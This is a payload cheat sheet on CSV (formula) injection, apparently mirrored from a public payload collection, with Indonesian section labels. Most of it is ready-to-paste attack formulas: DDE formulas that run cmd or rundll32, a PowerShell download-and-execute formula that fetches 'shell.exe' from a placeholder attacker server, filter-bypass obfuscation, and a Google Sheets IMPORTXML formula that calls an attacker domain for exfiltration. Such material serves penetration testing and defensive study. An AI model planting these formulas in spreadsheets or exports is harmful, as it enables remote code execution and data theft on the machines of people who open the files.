# CSV Injection

---

> Kategori: **Injection & Parsing** · Total Bab: **3** · Sumber: https://hexbrainai.com/payloads/CSV%20Injection

---

## 1. Overview

> Many web applications allow the user to download content such as templates for invoices or user settings to a CSV file. Many users choose to open the CSV file in either Excel, Libre Office or Open Office. When a web application does not properly validate the contents of the CSV file, it could lead to contents of a cell or many cells being executed.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#csv-injection

---

## 2. Methodology

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with:

```
=
+
–
@
```

Basic exploits with **Dynamic Data Exchange**.

- Spawn a calc
  ```
  DDE ("cmd";"/C calc";"!A0")A0
  @SUM(1+1)*cmd|' /C calc'!A0
  =2+5+cmd|' /C calc'!A0
  =cmd|' /C calc'!'A1'
  ```
- PowerShell download and execute
  ```
  =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0
  ```
- Prefix obfuscation and command chaining
  ```
  =AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
  =cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A
  =         cmd|'/c calc.exe'!A
  ```
- Using rundll32 instead of cmd
  ```
  =rundll32|'URL.dll,OpenURL calc.exe'!A
  =rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,OpenURL calc.exe'!A
  ```
- Using null characters to bypass dictionary filters. Since they are not spaces, they are ignored when executed.
  ```
  =    C    m D                    |        '/        c       c  al  c      .  e                  x       e  '   !   A
  ```

Technical details of the above payloads:

- `cmd` is the name the server can respond to whenever a client is trying to access the server
- `/C` calc is the file name which in our case is the calc(i.e the calc.exe)
- `!A0` is the item name that specifies unit of data that a server can respond when the client is requesting the data

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#methodology

---

## 3. Methodology > Google Sheets

Google Sheets allows some additional formulas that are able to fetch remote URLs:

- [IMPORTXML](https://support.google.com/docs/answer/3093342?hl=en)(url, xpath_query, locale)
- [IMPORTRANGE](https://support.google.com/docs/answer/3093340)(spreadsheet_url, range_string)
- [IMPORTHTML](https://support.google.com/docs/answer/3093339)(url, query, index)
- [IMPORTFEED](https://support.google.com/docs/answer/3093337)(url, [query], [headers], [num_items])
- [IMPORTDATA](https://support.google.com/docs/answer/3093335)(url)

So one can test blind formula injection or a potential for data exfiltration with:

```
=IMPORTXML("http://[ATTACKER.DOMAIN.TLD]/csv", "//a/@href")
```

Note: an alert will warn the user a formula is trying to contact an external resource and ask for authorization.

**Referensi:**
- https://support.google.com/docs/answer/3093342?hl=en
- https://support.google.com/docs/answer/3093340
- https://support.google.com/docs/answer/3093339
- https://support.google.com/docs/answer/3093337
- https://support.google.com/docs/answer/3093335
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#google-sheets
